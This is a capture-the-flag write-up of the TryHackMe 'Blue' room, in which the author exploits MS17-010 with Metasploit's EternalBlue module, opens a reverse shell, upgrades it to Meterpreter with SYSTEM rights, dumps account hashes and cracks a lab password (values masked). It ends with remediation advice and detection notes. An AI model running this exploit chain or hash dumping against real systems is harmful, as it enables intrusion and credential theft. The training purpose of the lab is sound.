---
title: Blue
slug: tryhackme-blue
summary: How an SMB finding led to SYSTEM access, a recovered lab password and three discovered flag files.
topic: general
difficulty: Easy
platform: TryHackMe
cover: /assets/writeup-covers/tryhackme-blue.svg
date: 2026-12-14
status: published
---

# Blue

**Dos Vathanak Botra · TryHackMe · 14 December 2026**

## From an SMB finding to SYSTEM access

Blue gave me a practical way to connect a vulnerability finding to its impact on a Windows server. I worked through the assigned TryHackMe machine, checked the identity of my remote session, examined local account records and recovered a lab password. I then located three challenge files across system and user directories.

I used [Philopater Shenouda’s Blue walkthrough](https://medium.com/@PhilopaterSh/tryhackme-blue-writeup-walkthrough-with-answers-765c273485e2) as a reference during the exercise. The terminal excerpts and screenshot in this article come from my saved lab evidence. I have added cited explanations to make the decisions and results easier to follow.

| Lab detail | My session |
| --- | --- |
| Target | `10.49.166.29` · `WIN-JO6REVNMMMP` |
| System | Windows Server 2012 R2 Datacenter, build 9600, x64 |
| Local connection address | `192.168.170.37` |
| Tools | Nmap · Metasploit Framework · CrackStation |
| Date | 14 December 2026 · Asia/Phnom_Penh |

## 01 · Identify the SMB weakness

**Borrowed reference — not my recording.** [D. Van Mosselbeen, Blue walkthrough](https://dvanmosselbeen.github.io/TryHackMe_writeups/blue/), Task 1.

```bash
sudo nmap -sV -sC --script vuln -oN /tmp/blue_nmap_scan $IP
```

Reference scan reported nine open TCP ports, including 135, 139 and 445, and an MS17-010 finding. See Appendix B for the summarized output from the different lab instance.


I started by scanning the assigned target. My notes record an Nmap scan using `--script vuln`, which pointed to MS17-010. That finding gave me a specific service and weakness to investigate. The saved Metasploit check records what the target reported.

```text
[+] 10.49.166.29:445 - Host is likely VULNERABLE to MS17-010! - Windows Server 2012 R2 Datacenter 9600 x64 (64-bit)
[+] 10.49.166.29:445 - The target is vulnerable.
```

The important parts were the endpoint `10.49.166.29:445`, the MS17-010 result and the Windows Server identification. Together, they connected the reported weakness to the machine I was testing. I kept MS17-010 as the finding name because this excerpt identifies the bulletin rather than one individual CVE.

> **Reference context** — [Microsoft’s MS17-010 bulletin](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010) describes SMBv1 flaws whose most severe impact is remote code execution. That explains why this finding deserved attention beyond ordinary file-sharing exposure.

With a matching SMB finding in the lab, my next step was to assess whether it could lead to access. I followed the EternalBlue exercise described in the walkthrough and saved the resulting session record.

## 02 · Establish a Windows command shell

Before the access attempt, I ran `show options`. The output records the selected module, the target, and the reverse-shell payload settings already present in my console.

```text
msf exploit(windows/smb/ms17_010_eternalblue) > show options

Module options (exploit/windows/smb/ms17_010_eternalblue):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS         10.49.166.29     yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT          445              yes       The target port (TCP)
   SMBDomain                       no        (Optional) The Windows domain to use for authentication. Only affects Windows Server 2008 R2, Windows 7
                                             , Windows Embedded Standard 7 target machines.
   SMBPass                         no        (Optional) The password for the specified username
   SMBUser                         no        (Optional) The username to authenticate as
   VERIFY_ARCH    true             yes       Check if remote architecture matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Wi
                                             ndows Embedded Standard 7 target machines.
   VERIFY_TARGET  true             yes       Check if remote OS matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Windows Embe
                                             dded Standard 7 target machines.


Payload options (windows/x64/shell/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     192.168.170.37   yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic Target



View the full module info with the info, or info -d command.
```

The module used `RHOSTS 10.49.166.29` and SMB port `445`. The payload was `windows/x64/shell/reverse_tcp`, with my local listener at `192.168.170.37:4444`. Both target-verification options were enabled. The transcript begins with these values already configured, so it does not show the commands that originally set them.

I used Metasploit’s EternalBlue module against the assigned server. At 13:58:40 in Phnom Penh, the connection opened a Windows command shell.

```text
msf exploit(windows/smb/ms17_010_eternalblue) > exploit
[*] Started reverse TCP handler on 192.168.170.37:4444
[*] 10.49.166.29:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.49.166.29:445      - Host is likely VULNERABLE to MS17-010! - Windows Server 2012 R2 Datacenter 9600 x64 (64-bit)
/usr/share/metasploit-framework/vendor/bundle/ruby/3.3.0/gems/recog-3.1.37/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
[*] 10.49.166.29:445      - Scanned 1 of 1 hosts (100% complete)
[+] 10.49.166.29:445 - The target is vulnerable.
[*] 10.49.166.29:445 - shellcode size: 1283
[*] 10.49.166.29:445 - numGroomConn: 12
[*] 10.49.166.29:445 - Target OS: Windows Server 2012 R2 Datacenter 9600
[+] 10.49.166.29:445 - got good NT Trans response
[+] 10.49.166.29:445 - got good NT Trans response
[+] 10.49.166.29:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.49.166.29:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.49.166.29:445 - good response status for nx: INVALID_PARAMETER
[+] 10.49.166.29:445 - good response status for nx: INVALID_PARAMETER
[*] Sending stage (336 bytes) to 10.49.166.29
[*] Command shell session 1 opened (192.168.170.37:4444 -> 10.49.166.29:49325) at 2026-12-13 22:58:40 -0800


Shell Banner:
Microsoft Windows [Version 6.3.9600]
-----
```

The connection line links my local endpoint to the target and assigns the new connection **session 1**. Below it, Windows reports version `6.3.9600`, consistent with the earlier server identification.

This was the first recorded result demonstrating remote command execution. A vulnerability check had identified a possible attack path, and the shell connection showed that the exercise had produced access on the target. I then moved on to inspecting the session itself.

## 03 · Upgrade the session and check my identity

I used Ctrl+Z to background session 1 and selected the shell-to-Meterpreter module. My first inputs, `SESSION 1` and `SESSIONS 1`, were rejected. I listed the active sessions, then used `set SESSION 1` and set the local connection address before running the upgrade.

```text
C:\Windows\system32>^Z
Background session 1? [y/N]  y
msf exploit(windows/smb/ms17_010_eternalblue) > use post/multi/manage/shell_to_meterpreter
msf post(multi/manage/shell_to_meterpreter) > SESSION 1
[-] Unknown command: SESSION. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > SESSIONS 1
[-] Unknown command: SESSIONS. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > sessions

Active sessions
===============

  Id  Name  Type               Information                                               Connection
  --  ----  ----               -----------                                               ----------
  1         shell x64/windows  Shell Banner: Microsoft Windows [Version 6.3.9600] -----  192.168.170.37:4444 -> 10.49.166.29:49325 (10.49.166.29)

msf post(multi/manage/shell_to_meterpreter) > set SESSION 1
SESSION => 1
msf post(multi/manage/shell_to_meterpreter) > set LHOST 192.168.170.37
LHOST => 192.168.170.37
msf post(multi/manage/shell_to_meterpreter) > run
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.168.170.37:4433
[*] Post module execution completed
msf post(multi/manage/shell_to_meterpreter) >
[*] Sending stage (255678 bytes) to 10.49.166.29
[*] Meterpreter session 2 opened (192.168.170.37:4433 -> 10.49.166.29:49377) at 2026-12-13 23:09:40 -0800
[*] Stopping exploit/multi/handler
```

This made the source of the new session explicit. The module reported that it was upgrading session 1, started a handler on local port 4433 and opened Meterpreter session 2. I then listed the sessions again. Uppercase `SESSIONS` was rejected in this console, while lowercase `sessions` displayed both connections.

```text
msf post(multi/manage/shell_to_meterpreter) > SESSIONS
[-] Unknown command: SESSIONS. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > sessions

Active sessions
===============

  Id  Name  Type                     Information                                             Connection
  --  ----  ----                     -----------                                             ----------
  1         shell x64/windows        Shell Banner: Microsoft Windows [Version 6.3.9600] ---  192.168.170.37:4444 -> 10.49.166.29:49325 (10.49.166.29
                                     --                                                      )
  2         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ WIN-JO6REVNMMMP                   192.168.170.37:4433 -> 10.49.166.29:49377 (10.49.166.29
                                                                                             )

msf post(multi/manage/shell_to_meterpreter) > session -i 2
[-] Unknown command: session. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > sessions -i 2
[*] Starting interaction with 2...

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

The session list identified session 2 as `meterpreter x64/windows` and associated it with `NT AUTHORITY\SYSTEM @ WIN-JO6REVNMMMP`. I initially typed `session -i 2`, corrected it to `sessions -i 2`, and then ran `getuid` inside Meterpreter.

The decisive line was `Server username: NT AUTHORITY\SYSTEM`. It confirmed that my Meterpreter session was running with SYSTEM privileges, a highly privileged local Windows identity.

The two recorded connections were eleven minutes apart. The timestamps in the logs use UTC−08:00, so I converted them to Phnom Penh time for the timeline.

| Session | Original timestamp · 13 December | Phnom Penh · 14 December |
| --- | --- | --- |
| 1 · Command shell | 22:58:40 −08:00 | 13:58:40 |
| 2 · Meterpreter | 23:09:40 −08:00 | 14:09:40 |

> **Reference context** — [Rapid7 documents shell and Meterpreter sessions separately](https://docs.rapid7.com/metasploit/manage-meterpreter-and-shell-sessions/). [Philopater’s walkthrough](https://medium.com/@PhilopaterSh/tryhackme-blue-writeup-walkthrough-with-answers-765c273485e2) includes shell conversion as part of the Blue exercise. I describe my result as a session upgrade followed by identity verification.

## 04 · Inspect the process context

After checking my identity, I ran `ps` to inspect the process list. The output shows PID `288`, `powershell.exe`, and PID `636`, `spoolsv.exe`, both running as SYSTEM. The latter was the process I selected for the migration step.

```text
meterpreter > ps

Process List
============

 PID   PPID  Name                  Arch  Session  User                          Path
 ---   ----  ----                  ----  -------  ----                          ----
 0     0     [System Process]
 4     0     System                x64   0
 248   4     smss.exe              x64   0
 288   1332  powershell.exe        x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
 292   2480  conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 340   332   csrss.exe
 392   384   csrss.exe
 400   332   wininit.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\wininit.exe
 428   384   winlogon.exe          x64   1        NT AUTHORITY\SYSTEM           C:\Windows\system32\winlogon.exe
 488   400   services.exe          x64   0
 496   400   lsass.exe             x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\lsass.exe
 564   488   svchost.exe           x64   0        NT AUTHORITY\SYSTEM
 608   488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 636   488   spoolsv.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\spoolsv.exe
 692   488   svchost.exe           x64   0        NT AUTHORITY\LOCAL SERVICE
 716   428   dwm.exe               x64   1        Window Manager\DWM-1          C:\Windows\system32\dwm.exe
 740   488   svchost.exe           x64   0        NT AUTHORITY\SYSTEM
 776   488   svchost.exe           x64   0        NT AUTHORITY\LOCAL SERVICE
 844   488   amazon-ssm-agent.exe  x64   0        NT AUTHORITY\SYSTEM           C:\Program Files\Amazon\SSM\amazon-ssm-agent.exe
 856   488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 876   740   badr.exe              x64   0        NT AUTHORITY\SYSTEM           C:\badr\badr.exe
 1000  488   svchost.exe           x64   0        NT AUTHORITY\LOCAL SERVICE
 1092  488   svchost.exe           x64   0        NT AUTHORITY\SYSTEM
 1200  876   conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 1324  488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 1400  488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 1876  844   ssm-agent-worker.exe  x64   0        NT AUTHORITY\SYSTEM           C:\Program Files\Amazon\SSM\ssm-agent-worker.exe
 1884  1876  conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 2096  428   LogonUI.exe           x64   1        NT AUTHORITY\SYSTEM           C:\Windows\system32\LogonUI.exe
 2232  288   conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 2428  488   msdtc.exe             x64   0        NT AUTHORITY\NETWORK SERVICE
 2480  636   cmd.exe               x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\cmd.exe
```

```text
meterpreter > migrate 636
[*] Migrating from 288 to 636...
[*] Migration completed successfully.
```

The first response records the source process, `288`, and the destination, `636`. The final response confirms that the move completed. This helped me distinguish the account associated with the session from the running process hosting it.

The identity check had already returned SYSTEM before the migration. I therefore treat this as a change of process context. It does not establish a new privilege level or a flaw in the Print Spooler itself.

## 05 · Examine the local account records

With SYSTEM access confirmed, I ran `hashdump`. The output lists Administrator with identifier 500, Guest with identifier 501 and Jon with identifier 1002. I retained all three records below. Jon was the lab account I followed into the password-recovery stage.

```text
meterpreter > hashdump
Administrator:500:[HASH MASKED]:[HASH MASKED]:::
Guest:501:[HASH MASKED]:[HASH MASKED]:::
Jon:1002:[HASH MASKED]:[HASH MASKED]:::
```

| Part of the record | What it tells me |
| --- | --- |
| `Jon` | The local account name. |
| `1002` | The account’s relative identifier in my saved record. |
| First hash field | The LM hash field shown by the tool. |
| Second hash field | The NTLM hash I submitted to CrackStation. |

Reading the fields mattered because I needed to carry the correct value into the next step. I used the NTLM field `[HASH MASKED]` and compared it with the value shown in my recovery screenshot.

## 06 · Recover the lab password

I submitted Jon’s NTLM hash to CrackStation through its website. The result reported one submitted hash and one recovered match. The screenshot below is the evidence I kept from that step.

![My CrackStation result showing one NTLM match for Jon’s lab hash and the recovered password](/assets/lab-evidence/blue-crackstation.webp)

Evidence F · The input hash matches Jon’s NTLM field in evidence E. CrackStation reports one cracked result and displays the recovered lab password.

| Recovery detail | Recorded result |
| --- | --- |
| Account | `Jon` |
| NTLM hash | `[HASH MASKED]` |
| Recovered lab password | `[PASSWORD MASKED]` |
| CrackStation summary | 1 submitted · 1 cracked · exact match |

The connection between evidence E and F is the matching hash. It shows how the account record I obtained led to the recovered password. This made the impact of the exposed account data concrete, even though the original record contained a hash rather than a plaintext password.

## 07 · Locate the three challenge files

I next searched for filenames beginning with `flag` and ending in `.txt`. The saved search returned three results.

```text
meterpreter > search -f flag*.txt /s

Found 3 results...
==================

Path                                  Size (bytes)  Modified (UTC)
----                                  ------------  --------------
c:\Users\Jon\Documents\flag3.txt      37            2026-07-31 13:29:31 -0700
c:\Windows\System32\config\flag2.txt  34            2026-07-31 13:26:04 -0700
c:\flag1.txt                          24            2026-07-31 13:24:49 -0700
```

| Location | Result | Why the location matters |
| --- | --- | --- |
| System drive root | `C:\flag1.txt` · 24 bytes | A file directly under the drive root. |
| Windows configuration directory | `C:\Windows\System32\config\flag2.txt` · 34 bytes | A sensitive system configuration location. |
| Jon’s Documents folder | `C:\Users\Jon\Documents\flag3.txt` · 37 bytes | A user-owned document location. |

The useful result was the spread across both system and user directories. It gave me specific file locations to report rather than a general claim that I could search the machine.

> **Reference context** — [Hritik Arya’s Blue writeup](https://medium.com/@hritikarya47/tryhackme-blue-walkthrough-7a0356c37669) explains the room’s location hints by connecting them to Windows directories. My recorded search lists the three paths shown above. The file discovery output is my evidence for this stage.

<details>
<summary>Borrowed flag-reading commands · answers redacted</summary>

Reference: [D. Van Mosselbeen, Task 5](https://dvanmosselbeen.github.io/TryHackMe_writeups/blue/). Not my recorded output.

```text
meterpreter > cat flag1.txt
[REDACTED]
meterpreter > cat flag2.txt
[REDACTED]
meterpreter > cat flag3.txt
[REDACTED]
```

</details>

## What the lab taught me

The strongest part of this exercise was connecting each result to a question. The SMB check identified a weakness, the shell showed its impact, `getuid` verified my access level, and the account record supplied the exact hash used in the recovery result.

For a future run, I would capture the Nmap results and account identity as soon as the first shell opens, alongside the terminal history. Those additions would connect the initial discovery and privilege level to the session record.

### How I would investigate this as a SOC analyst

I would begin with the target address and the two session times. I would compare SMB network activity and endpoint process events around that window, then review authentication activity for the exposed account. Those are proposed investigation steps informed by the lab, rather than actions I performed in the room.

| ATT&CK technique | Observation in this exercise |
| --- | --- |
| [T1057 · Process Discovery](https://attack.mitre.org/techniques/T1057/) | The full `ps` output in evidence D identifies the source and destination processes. |
| [T1003 · OS Credential Dumping](https://attack.mitre.org/techniques/T1003/) | Evidence E contains the Administrator, Guest and Jon account hash records. |
| [T1083 · File and Directory Discovery](https://attack.mitre.org/techniques/T1083/) | Evidence G lists three discovered file paths. |

## Finding and remediation

**Critical · Remote command execution through the vulnerable SMB service.** I rated the finding Critical in this lab because the exercise produced a remote session with confirmed SYSTEM access. That rating describes the demonstrated lab configuration.

I would prioritize the relevant [MS17-010 security updates](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010), disable SMBv1 where it is unnecessary and limit SMB access to the systems that require it. After containing a compromised host, exposed account credentials also need rotation and a review for reuse.

To verify remediation, I would check update inventory, the approved SMB configuration and network access rules, then confirm that required shares still work for authorized clients. Remediation was outside my recorded lab activity.

## Full recorded terminal session

The expandable record below contains the complete supplied `Pasted text.txt` in its original order, including repeated banners, input errors and blank lines. Passwords and hash values are masked for publication. The numbered sections above explain the main results.

<details>
<summary>Open the full original transcript</summary>

```text
msf exploit(windows/smb/ms17_010_eternalblue) > show options

Module options (exploit/windows/smb/ms17_010_eternalblue):

   Name           Current Setting  Required  Description
   ----           ---------------  --------  -----------
   RHOSTS         10.49.166.29     yes       The target host(s), see https://docs.metasploit.com/docs/using-metasploit/basics/using-metasploit.html
   RPORT          445              yes       The target port (TCP)
   SMBDomain                       no        (Optional) The Windows domain to use for authentication. Only affects Windows Server 2008 R2, Windows 7
                                             , Windows Embedded Standard 7 target machines.
   SMBPass                         no        (Optional) The password for the specified username
   SMBUser                         no        (Optional) The username to authenticate as
   VERIFY_ARCH    true             yes       Check if remote architecture matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Wi
                                             ndows Embedded Standard 7 target machines.
   VERIFY_TARGET  true             yes       Check if remote OS matches exploit Target. Only affects Windows Server 2008 R2, Windows 7, Windows Embe
                                             dded Standard 7 target machines.


Payload options (windows/x64/shell/reverse_tcp):

   Name      Current Setting  Required  Description
   ----      ---------------  --------  -----------
   EXITFUNC  thread           yes       Exit technique (Accepted: '', seh, thread, process, none)
   LHOST     192.168.170.37   yes       The listen address (an interface may be specified)
   LPORT     4444             yes       The listen port


Exploit target:

   Id  Name
   --  ----
   0   Automatic Target



View the full module info with the info, or info -d command.

msf exploit(windows/smb/ms17_010_eternalblue) > exploit
[*] Started reverse TCP handler on 192.168.170.37:4444
[*] 10.49.166.29:445 - Using auxiliary/scanner/smb/smb_ms17_010 as check
[+] 10.49.166.29:445      - Host is likely VULNERABLE to MS17-010! - Windows Server 2012 R2 Datacenter 9600 x64 (64-bit)
/usr/share/metasploit-framework/vendor/bundle/ruby/3.3.0/gems/recog-3.1.37/lib/recog/fingerprint/regexp_factory.rb:34: warning: nested repeat operator '+' and '?' was replaced with '*' in regular expression
[*] 10.49.166.29:445      - Scanned 1 of 1 hosts (100% complete)
[+] 10.49.166.29:445 - The target is vulnerable.
[*] 10.49.166.29:445 - shellcode size: 1283
[*] 10.49.166.29:445 - numGroomConn: 12
[*] 10.49.166.29:445 - Target OS: Windows Server 2012 R2 Datacenter 9600
[+] 10.49.166.29:445 - got good NT Trans response
[+] 10.49.166.29:445 - got good NT Trans response
[+] 10.49.166.29:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.49.166.29:445 - SMB1 session setup allocate nonpaged pool success
[+] 10.49.166.29:445 - good response status for nx: INVALID_PARAMETER
[+] 10.49.166.29:445 - good response status for nx: INVALID_PARAMETER
[*] Sending stage (336 bytes) to 10.49.166.29
[*] Command shell session 1 opened (192.168.170.37:4444 -> 10.49.166.29:49325) at 2026-12-13 22:58:40 -0800


Shell Banner:
Microsoft Windows [Version 6.3.9600]
-----


C:\Windows\system32>cls
cls


C:\Windows\system32>
Shell Banner:
Microsoft Windows [Version 6.3.9600]
-----


C:\Windows\system32>cls
cls


C:\Windows\system32>

C:\Windows\system32>Shell Banner:
'Shell' is not recognized as an internal or external command,
operable program or batch file.

C:\Windows\system32>Microsoft Windows [Version 6.3.9600]
'Microsoft' is not recognized as an internal or external command,
operable program or batch file.

C:\Windows\system32>-----
'-----' is not recognized as an internal or external command,
operable program or batch file.

C:\Windows\system32>
C:\Windows\system32>
C:\Windows\system32>C:\Windows\system32>cls
'C:\Windows\system32' is not recognized as an internal or external command,
operable program or batch file.

C:\Windows\system32>cls


C:\Windows\system32>
C:\Windows\system32>
C:\Windows\system32>C:\Windows\system32>
C:\Windows\system32>^Z
Background session 1? [y/N]  y
msf exploit(windows/smb/ms17_010_eternalblue) > use post/multi/manage/shell_to_meterpreter
msf post(multi/manage/shell_to_meterpreter) > SESSION 1
[-] Unknown command: SESSION. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > SESSIONS 1
[-] Unknown command: SESSIONS. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > sessions

Active sessions
===============

  Id  Name  Type               Information                                               Connection
  --  ----  ----               -----------                                               ----------
  1         shell x64/windows  Shell Banner: Microsoft Windows [Version 6.3.9600] -----  192.168.170.37:4444 -> 10.49.166.29:49325 (10.49.166.29)

msf post(multi/manage/shell_to_meterpreter) > set SESSION 1
SESSION => 1
msf post(multi/manage/shell_to_meterpreter) > set LHOST 192.168.170.37
LHOST => 192.168.170.37
msf post(multi/manage/shell_to_meterpreter) > run
[*] Upgrading session ID: 1
[*] Starting exploit/multi/handler
[*] Started reverse TCP handler on 192.168.170.37:4433
[*] Post module execution completed
msf post(multi/manage/shell_to_meterpreter) >
[*] Sending stage (255678 bytes) to 10.49.166.29
[*] Meterpreter session 2 opened (192.168.170.37:4433 -> 10.49.166.29:49377) at 2026-12-13 23:09:40 -0800
[*] Stopping exploit/multi/handler

msf post(multi/manage/shell_to_meterpreter) > SESSIONS
[-] Unknown command: SESSIONS. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > sessions

Active sessions
===============

  Id  Name  Type                     Information                                             Connection
  --  ----  ----                     -----------                                             ----------
  1         shell x64/windows        Shell Banner: Microsoft Windows [Version 6.3.9600] ---  192.168.170.37:4444 -> 10.49.166.29:49325 (10.49.166.29
                                     --                                                      )
  2         meterpreter x64/windows  NT AUTHORITY\SYSTEM @ WIN-JO6REVNMMMP                   192.168.170.37:4433 -> 10.49.166.29:49377 (10.49.166.29
                                                                                             )

msf post(multi/manage/shell_to_meterpreter) > session -i 2
[-] Unknown command: session. Did you mean sessions? Run the help command for more details.
msf post(multi/manage/shell_to_meterpreter) > sessions -i 2
[*] Starting interaction with 2...

meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
meterpreter > ps

Process List
============

 PID   PPID  Name                  Arch  Session  User                          Path
 ---   ----  ----                  ----  -------  ----                          ----
 0     0     [System Process]
 4     0     System                x64   0
 248   4     smss.exe              x64   0
 288   1332  powershell.exe        x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
 292   2480  conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 340   332   csrss.exe
 392   384   csrss.exe
 400   332   wininit.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\wininit.exe
 428   384   winlogon.exe          x64   1        NT AUTHORITY\SYSTEM           C:\Windows\system32\winlogon.exe
 488   400   services.exe          x64   0
 496   400   lsass.exe             x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\lsass.exe
 564   488   svchost.exe           x64   0        NT AUTHORITY\SYSTEM
 608   488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 636   488   spoolsv.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\spoolsv.exe
 692   488   svchost.exe           x64   0        NT AUTHORITY\LOCAL SERVICE
 716   428   dwm.exe               x64   1        Window Manager\DWM-1          C:\Windows\system32\dwm.exe
 740   488   svchost.exe           x64   0        NT AUTHORITY\SYSTEM
 776   488   svchost.exe           x64   0        NT AUTHORITY\LOCAL SERVICE
 844   488   amazon-ssm-agent.exe  x64   0        NT AUTHORITY\SYSTEM           C:\Program Files\Amazon\SSM\amazon-ssm-agent.exe
 856   488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 876   740   badr.exe              x64   0        NT AUTHORITY\SYSTEM           C:\badr\badr.exe
 1000  488   svchost.exe           x64   0        NT AUTHORITY\LOCAL SERVICE
 1092  488   svchost.exe           x64   0        NT AUTHORITY\SYSTEM
 1200  876   conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 1324  488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 1400  488   svchost.exe           x64   0        NT AUTHORITY\NETWORK SERVICE
 1876  844   ssm-agent-worker.exe  x64   0        NT AUTHORITY\SYSTEM           C:\Program Files\Amazon\SSM\ssm-agent-worker.exe
 1884  1876  conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 2096  428   LogonUI.exe           x64   1        NT AUTHORITY\SYSTEM           C:\Windows\system32\LogonUI.exe
 2232  288   conhost.exe           x64   0        NT AUTHORITY\SYSTEM           C:\Windows\system32\conhost.exe
 2428  488   msdtc.exe             x64   0        NT AUTHORITY\NETWORK SERVICE
 2480  636   cmd.exe               x64   0        NT AUTHORITY\SYSTEM           C:\Windows\System32\cmd.exe

meterpreter > migrate 636
[*] Migrating from 288 to 636...
[*] Migration completed successfully.
meterpreter > hashdump
Administrator:500:[HASH MASKED]:[HASH MASKED]:::
Guest:501:[HASH MASKED]:[HASH MASKED]:::
Jon:1002:[HASH MASKED]:[HASH MASKED]:::
meterpreter > search -f flag*.txt /s





Found 3 results...
==================

Path                                  Size (bytes)  Modified (UTC)
----                                  ------------  --------------
c:\Users\Jon\Documents\flag3.txt      37            2026-07-31 13:29:31 -0700
c:\Windows\System32\config\flag2.txt  34            2026-07-31 13:26:04 -0700
c:\flag1.txt                          24            2026-07-31 13:24:49 -0700

meterpreter >
meterpreter >
```

</details>

## Appendix B · Borrowed reference evidence

**Borrowed — not my terminal recording.** I did not retain the original enumeration output or flag-reading transcript. The examples below are from [D. Van Mosselbeen’s August 2021 Blue walkthrough](https://dvanmosselbeen.github.io/TryHackMe_writeups/blue/), Tasks 1 and 5. They describe a different lab instance and do not prove my own flag submissions.

<details>
<summary>B.1 · Nmap enumeration (borrowed, summarized)</summary>

```text
Reference host: 10.10.19.224 (JON-PC), August 2021
Open TCP ports: 135, 139, 445, 3389, 49152–49154, 49158–49159
SMB finding: MS17-010 / CVE-2017-0143
Reported risk: high
```

The source used Nmap service detection and vulnerability scripts. See the linked walkthrough for the original command and complete output.

</details>

<details>
<summary>B.2 · Flag retrieval (borrowed · spoilers)</summary>

```text
meterpreter > cat flag1.txt
[REDACTED]

meterpreter > cat flag2.txt
[REDACTED]

meterpreter > cat flag3.txt
[REDACTED]
```

</details>

## Evidence notes

This article combines the supplied terminal transcript, my lab notes, the CrackStation screenshot and cited reference context. The original transcript now establishes the order of configuration, execution, shell backgrounding, upgrade, session selection, identity verification, process inspection, migration, account records and file search. The complete record is available above.

The Nmap scan, commands that initially set the exploit options, first shell’s account identity, password-based login, actual flag contents and submissions, and session termination are still absent from this transcript. The record confirms SYSTEM for session 2. The file-search output labels its dates UTC while displaying −0700 offsets, so those modification times are not used to date the exercise.

## References and credit

- [TryHackMe · Blue](https://tryhackme.com/room/blue) — the assigned training room.

- [Philopater Shenouda · Blue walkthrough](https://medium.com/@PhilopaterSh/tryhackme-blue-writeup-walkthrough-with-answers-765c273485e2) — community guide consulted during the exercise.

- [Hritik Arya · Blue walkthrough](https://medium.com/@hritikarya47/tryhackme-blue-walkthrough-7a0356c37669) — additional reference for explaining findings and the room’s directory hints.

- [Microsoft · MS17-010](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2017/ms17-010) — SMBv1 vulnerability and update information.

- [Rapid7 · Manage Meterpreter and Shell Sessions](https://docs.rapid7.com/metasploit/manage-meterpreter-and-shell-sessions/) — session terminology and capabilities.

- [CrackStation](https://crackstation.net/) — the recovery service shown in my screenshot.

- MITRE ATT&CK — technique pages linked in the investigation table.

- Personal evidence — the complete supplied `Pasted text.txt`, my lab notes and the supplied CrackStation screenshot.
